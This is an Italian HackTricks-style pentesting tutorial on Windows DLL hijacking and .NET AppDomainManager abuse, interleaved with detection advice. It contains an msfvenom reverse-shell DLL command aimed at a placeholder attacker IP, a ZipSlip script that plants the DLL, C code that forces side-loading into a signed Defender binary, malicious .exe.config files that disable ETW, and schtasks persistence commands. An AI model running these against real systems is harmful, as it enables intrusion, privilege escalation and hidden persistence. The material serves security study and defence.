# <span class="translation-source-anchor" id="dll-hijacking"></span>Hijacking di DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Il hijacking di DLL consiste nel manipolare un'applicazione attendibile affinché carichi una DLL dannosa. Questo termine comprende diverse tattiche, come **spoofing, injection e side-loading di DLL**. Viene utilizzato principalmente per eseguire codice e mantenere la persistenza e, più raramente, per l'escalation dei privilegi. Nonostante qui l'attenzione sia rivolta all'escalation, il metodo di hijacking rimane lo stesso, indipendentemente dall'obiettivo.

### <span class="translation-source-anchor" id="common-techniques"></span>Tecniche comuni

Per il hijacking di DLL si utilizzano diversi metodi, ciascuno efficace in misura diversa a seconda della strategia adottata dall'applicazione per caricare le DLL:<sup>[[4]](#references)</sup>

1. **Sostituzione di DLL**: sostituire una DLL autentica con una dannosa, eventualmente usando il proxying di DLL per preservare le funzionalità della DLL originale.
2. **Hijacking dell'ordine di ricerca delle DLL**: inserire la DLL dannosa in un percorso di ricerca precedente a quello della DLL legittima, sfruttando l'ordine di ricerca dell'applicazione.
3. **Hijacking di DLL fantasma**: creare una DLL dannosa da far caricare all'applicazione, che la considera una DLL richiesta ma inesistente.
4. **Reindirizzamento delle DLL**: modificare parametri di ricerca come `%PATH%` o i file `.exe.manifest` / `.exe.local` per indirizzare l'applicazione verso la DLL dannosa.
5. **Sostituzione di DLL in WinSxS**: sostituire la DLL legittima con una controparte dannosa nella directory WinSxS, un metodo spesso associato al side-loading di DLL.
6. **Hijacking di DLL tramite percorso relativo**: inserire la DLL dannosa in una directory controllata dall'utente insieme all'applicazione copiata, in modo simile alle tecniche di esecuzione proxy di binari.

Un'applicazione può anche implementare un **proprio caricatore di DLL**. Un processo con privilegi elevati può enumerare una directory figlia, ad esempio `Libraries` o `Plugins`, e passare una DLL selezionata a un programma ausiliario, indipendentemente dal normale ordine di ricerca delle DLL di Windows. Se un altro account può creare file proprio in quella directory, consideralo un elemento da approfondire: verifica l'identità del processo, le ACL effettive della directory, la regola di selezione dei file e la raggiungibilità di un'operazione di caricamento. Una directory scrivibile accanto a un eseguibile non dimostra che il processo carichi DLL da quella directory.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Grafting post-installazione delle importazioni PE

Il side-loading classico lascia invariato il PE attendibile e prevale nella risoluzione dei nomi delle DLL. Il **grafting delle importazioni** , invece, modifica un PE già caricato dal programma attendibile. L'aggressore aggiunge un descrittore di importazione e le voci di ricerca/IAT associate per una DLL sotto il suo controllo. Quando Windows risolve ricorsivamente tale dipendenza, mappa la DLL aggiunta ed esegue il relativo codice di inizializzazione all'interno del processo, per il resto legittimo. Si tratta di una modifica del PE su disco, non della stessa operazione che consiste nel sostituire un puntatore a funzione IAT attivo con un hook in fase di esecuzione.<sup>[[31]](#references)[[32]](#references)</sup>

Il PE modificato può essere una DLL intermedia del fornitore anziché l'eseguibile avviato dall'utente o da Utilità di pianificazione. Una catena riutilizzabile è la seguente:<sup>[[32]](#references)</sup>

1. Copiare l'eseguibile legittimo e le relative dipendenze in una directory controllata dall'aggressore.
2. Modifica le strutture di importazione di una dipendenza affinché facciano riferimento alla DLL dannosa, mantenendo al contempo le esportazioni previste e il normale comportamento della dipendenza.
3. Configura un avvio automatico o un'attività pianificata per avviare l'eseguibile legittimo. Il loader carica la dipendenza modificata e poi la DLL appena importata. Consulta [Escalation dei privilegi con Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) per enumerare le attività.
4. Evita di eseguire operazioni dispendiose in `DllMain`; il loader osservato creava un thread di lavoro e proseguiva lì la decrittazione a fasi.

Questo differisce da una compromissione della catena di approvvigionamento lato fornitore quando il pacchetto del fornitore è integro e la modifica delle importazioni avviene dopo l'installazione. Analizza ogni modulo nella directory di staging, non solo l'EXE host: confronta gli elenchi delle importazioni e gli hash delle dipendenze con un'installazione sicuramente integra, verifica le firme e indaga sui binari del fornitore avviati da percorsi scrivibili insoliti, come `C:\ProgramData`. Un'attività pianificata che punta a un programma di segnalazione degli arresti anomali o a un programma di aggiornamento copiato in una directory simile è un punto di pivot particolarmente utile.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Hijacking di AppDomainManager (`<exe>.config` + assembly dell'attaccante)

Il classico sideloading di DLL non è l'unico modo per far caricare codice dell'attaccante a un processo attendibile **.NET Framework** . Se l'eseguibile di destinazione è un'applicazione **gestita** , anche CLR consulta un **file di configurazione dell'applicazione** con il nome dell'eseguibile (ad esempio `Setup.exe.config`). Quel file può definire un **AppDomainManager** personalizzato. Se la configurazione punta a un assembly controllato dall'attaccante e collocato accanto all'EXE, CLR lo carica **prima del normale percorso di esecuzione dell'applicazione** ed esegue il codice all'interno del processo attendibile.<sup>[[24]](#references)</sup>

Secondo lo schema di configurazione di .NET Framework di Microsoft, devono essere presenti sia `<appDomainManagerAssembly>` sia `<appDomainManagerType>` perché venga utilizzato il gestore personalizzato.<sup>[[16]](#references)[[17]](#references)</sup>

Configurazione minima:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Gestore minimo:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Note pratiche:
- Questa tecnica è specifica di **.NET Framework** . Si basa sull'analisi della configurazione da parte di CLR, non sull'ordine di ricerca delle DLL di Win32.
- L'host deve essere effettivamente un **EXE gestito**. Per un'analisi rapida: `sigcheck -m target.exe`, `corflags target.exe` oppure verifica la presenza dell'**intestazione CLR Runtime** nei metadati PE.
- Il nome del file di configurazione deve corrispondere esattamente a quello dell'eseguibile (`<binary>.config`) e di solito si trova **accanto all'EXE**.
- Questa tecnica è utile con **binari Microsoft o di fornitori firmati** , perché l'EXE attendibile rimane intatto mentre l'assembly gestito dannoso viene eseguito nel processo.
- Se hai già accesso in scrittura a una directory di installazione o aggiornamento, il hijacking di AppDomainManager può essere usato come **prima fase**, seguito dal sideloading classico di DLL o dal caricamento riflessivo per le fasi successive.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Tipo AppDomainManager firmato come gadget del file di configurazione

Il consueto hijacking di AppDomainManager tramite configurazione descritto sopra punta a un assembly dell'attaccante. Un diverso percorso di .NET Framework usa un **assembly firmato**, predisposto accanto all'host o comunque risolvibile, il cui tipo gestore legge dati ausiliari controllati dall'attaccante. L'attaccante deve comunque controllare il file `.exe.config` adiacente all'host gestito e i file secondari; la firma dell'assembly selezionato non rende sicuro l'input di configurazione. Il meccanismo di configurazione è un comportamento consolidato di AppDomainManager, mentre la concatenazione tramite tipo firmato descritta di seguito è stata osservata nell'analisi di NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

In quella catena, la configurazione seleziona `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` da `Microsoft.HostIntegration.Connectors`. La sua inizializzazione cerca `fabric.config` nella directory dell'applicazione. Una voce `customType` specifica `System.Resources.ResXResourceSet` e fornisce `Resources.resx` come argomento del costruttore, raggiungendo un parser di risorse senza distribuire una DLL manager creata dall'aggressore. Ciò richiede che l'assembly firmato relativo ad AppFabric e le classi del framework indicate siano risolti nel sistema di destinazione; non è una proprietà universale di qualsiasi EXE gestito.<sup>[[35]](#references)</sup> Un AppDomainManager configurato richiede inoltre un'applicazione con attendibilità totale; altrimenti il CLR genera `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Il contenuto di `Resources.resx` è il punto di deserializzazione, non un semplice file di dati; vedi [da RESX a BinaryFormatter e XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Nella fase segnalata, il caricatore XAML ricavava inoltre la chiave AES dall'hash SHA-256 della **riga di comando completa dell'host convertita in minuscolo** e usava i primi 16 byte del blob decodificato come IV. Riprodurre i file con una riga di comando diversa causa quindi un errore di decrittografia prima che venga caricato il successivo XAML.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager come downloader e bootstrap per attività pianificate

Uno schema pratico di intrusione consiste nell'abbinare l'EXE gestito attendibile sia a un `*.config` malevolo sia a una DLL AppDomainManager malevola che funge solo da **piccolo bootstrap**:<sup>[[25]](#references)</sup>

1. L'utente avvia un programma di installazione o un aggiornamento .NET firmato da un percorso plausibile, ad esempio `%USERPROFILE%\Downloads`.
2. La configurazione adiacente fa sì che il CLR carichi l'assembly dell'aggressore **prima** che inizi la logica dell'applicazione legittima.
3. Il manager malevolo applica un **controllo del percorso** (ad esempio, prosegue solo se l'EXE host è in esecuzione da `Downloads` e consente l'esecuzione del secondo stadio solo da `%LOCALAPPDATA%`).
4. Se il controllo viene superato, scarica il payload effettivo in un percorso scrivibile dall'utente, ad esempio `%LOCALAPPDATA%\PerfWatson2.exe`, e stabilisce la persistenza con un'attività pianificata.

Perché questa variante è importante:
- L'EXE host firmato rimane invariato, quindi un'analisi preliminare che calcola l'hash solo del binario principale potrebbe non rilevare la compromissione.
- La semplice **elusione dell'analisi basata sul percorso** è comune: spostare la triade ZIP/EXE/DLL sul Desktop, in Temp o in un percorso sandbox può interrompere intenzionalmente la catena.
- La DLL AppDomainManager del primo stadio può rimanere piccola e poco appariscente, mentre l'impianto vero e proprio viene scaricato in seguito.

Esempio minimo di persistenza frequentemente osservato con questo schema:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` significa **livello massimo disponibile** per quell'utente/sessione; da solo non garantisce l'elevazione a SYSTEM.
- Spesso questa tecnica è più correttamente classificata come **esecuzione/persistenza tramite abuso della configurazione .NET** che come classico dirottamento dell'ordine di ricerca di una DLL mancante, anche se gli operatori combinano frequentemente entrambe le tecniche.

Elementi utili per il rilevamento:
- Eseguibili .NET firmati avviati da **percorsi di estrazione ZIP**, `Downloads`, `%TEMP%` o altre cartelle scrivibili dall'utente, con un `<exe>.config` **nella stessa directory** .
- Nuove attività pianificate la cui azione punta a `%LOCALAPPDATA%`, `%APPDATA%` o `Downloads` e i cui nomi imitano gli aggiornamenti di browser o fornitori.
- Processi bootstrap gestiti di breve durata che scaricano immediatamente un altro EXE e poi avviano `schtasks.exe`.
- Campioni che terminano prematuramente se il percorso dell'eseguibile non corrisponde a una directory prevista del profilo utente.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Dirottare un'attività pianificata esistente per riavviare la catena di sideloading

Per la persistenza, non cercare soltanto di **creare una nuova attività**. Alcuni gruppi di intrusione aspettano che un programma di installazione legittimo crei una **normale attività di aggiornamento** e poi **riscrivono l'azione dell'attività** , così il nome, l'autore e il trigger esistenti continuano a sembrare familiari ai difensori.

Flusso di lavoro riutilizzabile:
1. Installare/eseguire il software legittimo e individuare l'attività che crea normalmente.
2. Esportare l'XML dell'attività e annotare i valori correnti `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Sostituire solo l'azione, in modo che l'attività avvii il proprio **EXE host attendibile** da una directory di staging scrivibile dall'utente, che poi carica lateralmente il payload reale o lo carica tramite AppDomain.
4. Registrare nuovamente lo stesso nome dell'attività invece di creare un nuovo artefatto di persistenza evidente.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Perché è più furtivo:
- Il nome dell'attività può continuare a sembrare legittimo (per esempio, quello di un aggiornamento di un fornitore).
- Il **servizio Utilità di pianificazione** la avvia, quindi la convalida del processo padre/antenato spesso rileva la catena di pianificazione prevista invece di `explorer.exe`.
- I team DFIR che cercano solo **nuovi nomi di attività** potrebbero non rilevare un'attività già registrata la cui azione ora punta a `%LOCALAPPDATA%`, `%APPDATA%` o un altro percorso controllato dall'autore dell'attacco.

Verifiche rapide:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Confrontare l'XML di `C:\Windows\System32\Tasks\*` e i metadati `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` con una baseline.
- Generare un avviso quando una **attività di aggiornamento dall'aspetto legittimo** viene eseguita da **directory scrivibili dall'utente** o avvia un EXE .NET con un file `*.config` nella stessa directory.

> [!TIP]
> Per una catena illustrata passo passo che combina lo staging HTML, configurazioni AES-CTR e impianti .NET con il sideloading di DLL, consulta il flusso di lavoro seguente.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Associare una fase caricata lateralmente alla riga di comando del servizio

Una DLL caricata lateralmente può richiedere più del nome previsto dell'EXE host e della DLL. Mandiant ha descritto un loader che vincola la decrittografia del payload a un argomento della riga di comando e al nome del suo eseguibile host.<sup>[[33]](#references)</sup> In una catena successiva supportata da un servizio, un host legittimo copiato ha caricato un `mscoree.dll` adiacente, che esportava `LockClrVersion` e decrittografava la fase incorporata solo dopo aver derivato una chiave AES-128 dall'argomento del servizio e dal nome di base dell'eseguibile host. Ogni input veniva troncato o completato con NUL fino a 16 byte; la chiave byte per byte era `argument XOR embedded_key XOR executable_basename`, quindi il payload veniva decrittografato con AES-CBC senza padding. Rinominare l'host o avviarlo senza l'argomento previsto modifica la chiave e impedisce la decrittografia di questa fase, anche se la DLL continua a essere caricata. Quando riproduci o analizzi questa variante, mantieni esattamente l’argomento della riga di comando e il nome base.<sup>[[34]](#references)</sup>

Si tratta di un **controllo del payload aggiunto al normale DLL side-loading**, non di una nuova regola per l’ordine di ricerca delle DLL né, di per sé, di una primitiva per l’escalation dei privilegi. Il livello di privilegi risultante dipende dal contesto di sicurezza del servizio. Il [flusso di lavoro C2 tramite issue/file di GitHub](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) documenta separatamente il trasporto successivo.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Individuare le DLL mancanti

Il modo più comune per trovare le DLL mancanti in un sistema consiste nell’eseguire [Procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) di Sysinternals e **impostare** i **seguenti 2 filtri**:

![Tecniche comuni - Individuare le DLL mancanti: il modo più comune per trovare le DLL mancanti in un sistema consiste nell’eseguire Procmon di Sysinternals e impostare i seguenti 2 filtri](<../../../images/image (961).png>)

![Tecniche comuni - Individuare le DLL mancanti: il modo più comune per trovare le DLL mancanti in un sistema consiste nell’eseguire Procmon di Sysinternals e impostare i seguenti 2 filtri](<../../../images/image (230).png>)

e visualizzare soltanto l’**attività del file system**:

![Tecniche comuni - Individuare le DLL mancanti: e visualizzare soltanto l’attività del file system](<../../../images/image (153).png>)

Se stai cercando **DLL mancanti in generale** , **lascia** Procmon in esecuzione per alcuni **secondi**.\
Se stai cercando una **DLL mancante in un eseguibile specifico**, imposta un altro filtro, ad esempio **"Process Name" "contains" `<exec name>`**, esegui il programma e interrompi l’acquisizione degli eventi.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Sfruttare le DLL mancanti

Per aumentare i privilegi, cerca una **DLL che un processo con privilegi elevati tenta di caricare** da una posizione in cui puoi scrivere. Ciò può accadere quando hai il controllo di una directory esaminata prima di quella contenente la DLL legittima, oppure quando la DLL richiesta non esiste e puoi scrivere in una delle directory esaminate.

### <span class="translation-source-anchor" id="dll-search-order"></span>Ordine di ricerca delle DLL

**Nella** [**documentazione Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **puoi trovare informazioni dettagliate su come vengono caricate le DLL.**

Le **applicazioni Windows** cercano le DLL seguendo una serie di **percorsi di ricerca predefiniti**, rispettando una sequenza specifica. Il dirottamento di DLL si verifica quando una DLL dannosa viene collocata strategicamente in una di queste directory, in modo da essere caricata prima della DLL autentica. Per evitare questo problema, assicurati che l’applicazione usi percorsi assoluti per fare riferimento alle DLL necessarie.

Di seguito è riportato l’**ordine di ricerca delle DLL nei sistemi a 32 bit** :

1. La directory da cui è stata caricata l’applicazione.
2. La directory di sistema. Usa la funzione [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) per ottenere il percorso di questa directory.(_C:\Windows\System32_)
3. La directory di sistema a 16 bit. Non esiste alcuna funzione per ottenere il percorso di questa directory, ma la directory viene comunque esaminata. (_C:\Windows\System_)
4. La directory di Windows. Usa la funzione [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) per ottenere il percorso di questa directory.
   1. (_C:\Windows_)
5. La directory corrente.
6. Le directory elencate nella variabile d'ambiente PATH. Nota che non include il percorso per applicazione specificato dalla chiave del Registro di sistema **App Paths** . La chiave **App Paths** non viene usata per calcolare il percorso di ricerca delle DLL.

Questo è l'ordine di ricerca **predefinito** con **SafeDllSearchMode** abilitato. Quando è disabilitato, la directory corrente sale al secondo posto. Per disabilitare questa funzionalità, crea il valore del Registro di sistema **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** e impostalo su 0 (è abilitata per impostazione predefinita).

Se la funzione [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) viene chiamata con **LOAD_WITH_ALTERED_SEARCH_PATH** , la ricerca inizia nella directory del modulo eseguibile che **LoadLibraryEx** sta caricando.

Infine, una DLL può essere caricata usando il percorso assoluto anziché il nome. In tal caso, Windows cerca la DLL stessa solo in quel percorso; le dipendenze richieste per nome seguono comunque l'ordine di ricerca applicabile.

Esistono altri modi per modificare l'ordine di ricerca, ma non li spiegherò qui.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Combinare una scrittura arbitraria di file con un attacco di hijacking tramite DLL mancante

**Tecnica correlata:** [commutazione dei punti di montaggio controllata da oplock contro la correzione con privilegi elevati](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Usa i filtri di **ProcMon** (`Process Name` = EXE di destinazione, `Path` termina con `.dll`, `Result` = `NAME NOT FOUND`) per raccogliere i nomi delle DLL che il processo cerca, ma non trova.<sup>[[14]](#references)</sup>
2. Se il binario viene eseguito secondo una **pianificazione/come servizio**, una DLL con uno di quei nomi, inserita nella **directory dell'applicazione** (voce n. 1 nell'ordine di ricerca), verrà caricata alla successiva esecuzione. In un caso relativo a uno scanner .NET, il processo cercava `hostfxr.dll` in `C:\samples\app\` prima di caricare la copia autentica da `C:\Program Files\dotnet\fxr\...`.
3. Crea una DLL payload (ad es. una shell inversa) con qualsiasi esportazione: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Se la tua primitiva è una **scrittura arbitraria in stile ZipSlip**, crea un archivio ZIP con una voce che esca dalla directory di estrazione, in modo che la DLL finisca nella cartella dell'applicazione:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Consegna l'archivio alla cartella condivisa/posta in arrivo monitorata; quando l'attività pianificata riavvia il processo, questo carica la DLL malevola ed esegue il tuo codice con l'account del servizio.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Posizionamento basato sulla configurazione in una directory per il side-loading di DLL

Una **configurazione delle risorse** scaricata da remoto, non solo un manifesto di aggiornamento eseguibile, può determinare dove un client salva i file scaricati. Nelle versioni interessate del metodo di input Sogou per Windows precedenti alla 16.10, `SGTool.exe --appid=scdreg -update` scaricava via HTTP la configurazione delle icone del dizionario personalizzato. La risposta usava AES-256-CBC con una chiave e un vettore di inizializzazione incorporati in `SGTool.exe`, quindi la cifratura non autenticava il server. Un aggressore in grado di controllare la risoluzione DNS o la risposta HTTP poteva fornire una configurazione cifrata sostitutiva. Gli URL di download, i corrispondenti valori `md5` e i campi di destinazione `icon` potevano essere modificati insieme; il checksum convalidava i file scelti dall'aggressore, non la loro provenienza dal fornitore.<sup>[[36]](#references)</sup>

Traccia il percorso **campo di configurazione → file salvato → trigger di esecuzione**. In questo caso, le voci di icone contraffatte salvavano un eseguibile firmato come `\SogouInput\Components\SogouComMgr.exe` e una DLL come `\SogouInput\Components\libcef.dll`. Un'installazione o un caricamento successivi di un componente avviano il gestore sostituito, che carica la DLL adiacente. In alternativa, il gestore legittimo può avviare l'eseguibile helper predisposto da una directory `\Components\biz_center\<version_number>\` con versione durante la gestione di `-invoke BizCenterComBundle BizCenterCom`; l'helper esegue quindi il side-loading della DLL adiacente. Questi percorsi non possono essere utilizzati contemporaneamente: il primo sostituisce il gestore necessario al secondo. Entrambi possono compromettere l'applicazione e una nuova versione del componente può ignorare la directory predisposta con versione. L'esecuzione avviene nel contesto del componente, non necessariamente con privilegi elevati. Per il confine correlato dei metadati/checksum non autenticati, vedi [dirottamento dell'aggiornamento automatico](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Forzare il side-loading tramite RTL_USER_PROCESS_PARAMETERS.DllPath

Un metodo avanzato per influenzare in modo deterministico il percorso di ricerca delle DLL di un processo appena creato consiste nell'impostare il campo DllPath in RTL_USER_PROCESS_PARAMETERS quando si crea il processo con le API native di ntdll. Fornendo qui una directory controllata dall'autore dell'attacco, è possibile forzare un processo di destinazione che risolve una DLL importata tramite nome (senza percorso assoluto e senza usare i flag di caricamento sicuro) a caricare una DLL dannosa da quella directory.

Idée clé
- Crea i parametri del processo con RtlCreateProcessParametersEx e specifica un DllPath personalizzato che punti alla cartella sotto il tuo controllo (ad es. la directory in cui si trovano il dropper/l'unpacker).
- Crea il processo con RtlCreateUserProcess. Quando il binario di destinazione risolve una DLL tramite nome, il loader consulta il DllPath fornito durante la risoluzione, consentendo un side-loading affidabile anche quando la DLL dannosa non si trova nella stessa directory dell'EXE di destinazione.

Notes/limitations
- Questo influisce sul processo figlio in fase di creazione; è diverso da SetDllDirectory, che influisce solo sul processo corrente.
- La destinazione deve importare o caricare con LoadLibrary una DLL tramite nome (senza percorso assoluto e senza usare LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- Le KnownDLL e i percorsi assoluti codificati nel programma non possono essere dirottati. Le esportazioni inoltrate e SxS possono modificare l'ordine di precedenza.

Esempio C minimale (ntdll, stringhe wide, gestione degli errori semplificata):

<details>
<summary>Esempio C completo: forzare il side-loading di DLL tramite RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Esempio di utilizzo operativo
- Inserisci una xmllite.dll dannosa (che esporti le funzioni richieste o faccia da proxy a quella reale) nella directory DllPath.
- Avvia un binario firmato noto per cercare xmllite.dll tramite nome usando la tecnica descritta sopra. Il loader risolve l'importazione tramite il DllPath fornito ed esegue il side-loading della DLL.

Questa tecnica è stata osservata nel mondo reale per innescare catene di side-loading a più fasi: un launcher iniziale rilascia una DLL helper, che a sua volta avvia un binario firmato da Microsoft e vulnerabile al dirottamento con un DllPath personalizzato per forzare il caricamento della DLL dell'autore dell'attacco da una directory di staging.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Dirottamento di AppDomainManager di .NET tramite `.exe.config`

Per le applicazioni di destinazione **.NET Framework** , è possibile eseguire il side-loading **prima di `Main()`** senza modificare la memoria, abusando del file **`.exe.config`** adiacente dell'applicazione. Invece di affidarsi soltanto all'ordine di ricerca delle DLL di Win32, l'autore dell'attacco colloca un EXE .NET legittimo accanto a un file di configurazione dannoso e a uno o più assembly sotto il suo controllo.

Come funziona la catena:<sup>[[15]](#references)[[22]](#references)</sup>
1. L’EXE host si avvia e la **CLR legge `<exe>.config`**.
2. La configurazione imposta **`<appDomainManagerAssembly>`** e **`<appDomainManagerType>`** , così il runtime istanzia un `AppDomainManager` controllato dall’aggressore.
3. Il manager malevolo ottiene l’**esecuzione prima di `Main()`** all’interno del processo host attendibile.
4. La stessa configurazione può forzare la CLR a risolvere prima gli assembly locali (ad esempio `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) e indebolire la convalida/la telemetria del runtime senza patch inline.

Schema tipico delle campagne (la gerarchia esatta può variare in base alla direttiva/versione della CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Perché è utile:
- **`<probing privatePath="."/>`** mantiene la risoluzione degli assembly nella directory dell’applicazione, trasformando la cartella in una superficie prevedibile per il sideloading.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** spostano l’esecuzione nel codice dell’aggressore durante l’inizializzazione della CLR, prima che venga eseguita la logica legittima dell’app.<sup>[[16]](#references)[[17]](#references)</sup>
